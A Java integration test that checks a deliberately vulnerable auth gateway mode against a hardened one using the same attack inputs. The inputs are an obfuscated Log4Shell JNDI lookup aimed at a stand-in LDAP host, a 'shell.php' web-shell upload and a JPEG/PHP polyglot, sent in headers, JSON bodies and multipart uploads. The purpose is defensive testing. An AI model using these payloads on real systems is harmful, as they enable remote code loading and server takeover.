package com.authguard.gateway.integration;

import static com.authguard.gateway.support.TestImages.MARKER;
import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.multipart;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import com.authguard.gateway.risk.RiskScoreService;
import com.authguard.gateway.risk.RiskWindowStore;
import com.authguard.gateway.support.InMemoryRiskWindowStore;
import com.authguard.gateway.support.TestImages;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.test.context.TestConfiguration;
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Import;
import org.springframework.context.annotation.Primary;
import org.springframework.http.MediaType;
import org.springframework.mock.web.MockMultipartFile;
import org.springframework.test.context.DynamicPropertyRegistry;
import org.springframework.test.context.DynamicPropertySource;
import org.springframework.test.web.servlet.MockMvc;

/**
 * 같은 공격 요청을 vulnerable(authguard.hardened=false) 과 hardened(true) 게이트웨이에 보내 결과 차이를 검증한다.
 * Redis 대신 같은 의미의 메모리 슬라이딩 윈도우를 쓰고, Redis 헬스 체크도 꺼서 Redis 없이 돈다
 * (Redis 자체는 RedisRiskWindowStoreTest 가 검증).
 */
class ModeComparisonIntegrationTest {

    static final String JNDI = "${${lower:j}ndi:ldap://mock-ldap-sink:1389/a}";
    static final String ARTEX_UA = "artex-enrich/1.0";

    static Path dataDir;

    static {
        try {
            dataDir = Files.createTempDirectory("authguard-it");
        } catch (Exception e) {
            throw new IllegalStateException(e);
        }
    }

    static void dirs(DynamicPropertyRegistry r, String mode) {
        r.add("authguard.upload.quarantine-dir", () -> dataDir.resolve(mode + "/quarantine").toString());
        r.add("authguard.upload.vulnerable-dir", () -> dataDir.resolve(mode + "/vulnerable").toString());
    }

    @TestConfiguration
    static class InMemoryStoreConfig {
        @Bean
        @Primary
        InMemoryRiskWindowStore inMemoryRiskWindowStore() {
            return new InMemoryRiskWindowStore();
        }
    }

    static MockMultipartFile file(String name, byte[] bytes) {
        return new MockMultipartFile("file", name, "image/jpeg", bytes);
    }

    @Nested
    @SpringBootTest(properties = {"authguard.hardened=false", "management.health.redis.enabled=false"})
    @AutoConfigureMockMvc
    @Import(InMemoryStoreConfig.class)
    class Vulnerable {
        @Autowired MockMvc mvc;
        @Autowired RiskScoreService risk;
        @Autowired InMemoryRiskWindowStore store;

        @DynamicPropertySource
        static void props(DynamicPropertyRegistry r) {
            dirs(r, "vulnerable");
        }

        @BeforeEach
        void reset() {
            store.clear();
        }

        @Test
        void JNDI_헤더가_필터를_통과한다() throws Exception {
            mvc.perform(get("/actuator/health").header("X-Api-Version", JNDI)).andExpect(status().isOk());
        }

        @Test
        void 웹쉘_php_파일이_원본_이름_그대로_저장된다() throws Exception {
            mvc.perform(multipart("/api/documents/id-card")
                            .file(file("shell.php", TestImages.WEBSHELL.getBytes(StandardCharsets.US_ASCII))))
                    .andExpect(status().isOk())
                    .andExpect(jsonPath("$.storedAs").value("shell.php"));
            assertThat(dataDir.resolve("vulnerable/vulnerable/shell.php")).exists();
        }

        @Test
        void 폴리글롯의_웹쉘_마커가_저장_파일에_살아남는다() throws Exception {
            mvc.perform(multipart("/api/documents/id-card").file(file("poly.jpg", TestImages.jpegPolyglot())))
                    .andExpect(status().isOk());
            byte[] saved = Files.readAllBytes(dataDir.resolve("vulnerable/vulnerable/poly.jpg"));
            assertThat(TestImages.contains(saved, MARKER)).isTrue();
        }

        @Test
        void ARTEX_지문에_위험_점수가_쌓이지_않는다() throws Exception {
            mvc.perform(get("/actuator/health").header("User-Agent", ARTEX_UA)).andExpect(status().isOk());
            assertThat(risk.score("127.0.0.1")).isZero();
        }
    }

    @Nested
    @SpringBootTest(properties = {"authguard.hardened=true", "management.health.redis.enabled=false"})
    @AutoConfigureMockMvc
    @Import(InMemoryStoreConfig.class)
    class Hardened {
        @Autowired MockMvc mvc;
        @Autowired RiskScoreService risk;
        @Autowired InMemoryRiskWindowStore store;
        @Autowired RiskWindowStore activeStore;

        @DynamicPropertySource
        static void props(DynamicPropertyRegistry r) {
            dirs(r, "hardened");
        }

        @BeforeEach
        void reset() {
            store.clear();
        }

        @Test
        void 테스트는_메모리_저장소를_쓴다() {
            assertThat(activeStore).isSameAs(store);
        }

        @Test
        void JNDI_헤더는_400_으로_거부되고_점수가_오른다() throws Exception {
            mvc.perform(get("/actuator/health").header("X-Api-Version", JNDI)).andExpect(status().isBadRequest());
            assertThat(risk.score("127.0.0.1")).isEqualTo(80);
        }

        @Test
        void JSON_본문의_JNDI_도_거부하고_정상_JSON_은_컨트롤러까지_전달한다() throws Exception {
            mvc.perform(post("/api/auth/login").contentType(MediaType.APPLICATION_JSON)
                            .content("{\"username\":\"" + JNDI + "\",\"password\":\"x\"}"))
                    .andExpect(status().isBadRequest());
            store.clear();
            mvc.perform(post("/api/auth/login").contentType(MediaType.APPLICATION_JSON)
                            .content("{\"username\":\"demo\",\"password\":\"demo-pass-1234\"}"))
                    .andExpect(status().isOk())
                    .andExpect(jsonPath("$.decision").value("NORMAL"))
                    .andExpect(jsonPath("$.authenticated").value(true));
        }

        @Test
        void 웹쉘_php_파일은_검증_단계에서_거부된다() throws Exception {
            mvc.perform(multipart("/api/documents/id-card")
                            .file(file("shell.php.jpg", TestImages.jpegPolyglot())))
                    .andExpect(status().isUnprocessableEntity())
                    .andExpect(jsonPath("$.rejectedAt").value("1-validate"));
        }

        @Test
        void 폴리글롯은_리인코딩되어_마커_없이_UUID_로_격리_저장된다() throws Exception {
            var res = mvc.perform(multipart("/api/documents/id-card").file(file("poly.jpg", TestImages.jpegPolyglot())))
                    .andExpect(status().isOk())
                    .andExpect(jsonPath("$.mediaType").value("image/jpeg"))
                    .andReturn();
            String id = com.jayway.jsonpath.JsonPath.read(res.getResponse().getContentAsString(), "$.id");
            Path saved = dataDir.resolve("hardened/quarantine/" + id + ".jpg");
            assertThat(saved).exists();
            assertThat(TestImages.contains(Files.readAllBytes(saved), MARKER)).isFalse();
            assertThat(dataDir.resolve("hardened/vulnerable/poly.jpg")).doesNotExist();
        }

        @Test
        void 로그인_실패와_ARTEX_지문이_쌓이면_STEP_UP_을_거쳐_BLOCKED() throws Exception {
            String bad = "{\"username\":\"demo\",\"password\":\"wrong\"}";
            mvc.perform(post("/api/auth/login").contentType(MediaType.APPLICATION_JSON).content(bad))
                    .andExpect(status().isUnauthorized())
                    .andExpect(jsonPath("$.decision").value("NORMAL"));            // 10
            mvc.perform(get("/actuator/health").header("User-Agent", ARTEX_UA));  // +50 = 60
            mvc.perform(post("/api/auth/login").contentType(MediaType.APPLICATION_JSON)
                            .content("{\"username\":\"demo\",\"password\":\"demo-pass-1234\"}"))
                    .andExpect(status().is(428))
                    .andExpect(jsonPath("$.decision").value("STEP_UP_REQUIRED"));
            mvc.perform(get("/actuator/health").header("User-Agent", ARTEX_UA));  // +50 = 110
            mvc.perform(post("/api/auth/login").contentType(MediaType.APPLICATION_JSON)
                            .content("{\"username\":\"demo\",\"password\":\"demo-pass-1234\"}"))
                    .andExpect(status().isForbidden())
                    .andExpect(jsonPath("$.decision").value("BLOCKED"));
        }

        @Test
        void 짧은_시간의_404_폭증은_RECON_BURST_로_잡힌다() throws Exception {
            for (int i = 0; i <= 20; i++) {
                mvc.perform(get("/api/documents/probe-" + i)).andExpect(status().isNotFound());
            }
            assertThat(risk.score("127.0.0.1")).isEqualTo(30);
        }
    }
}
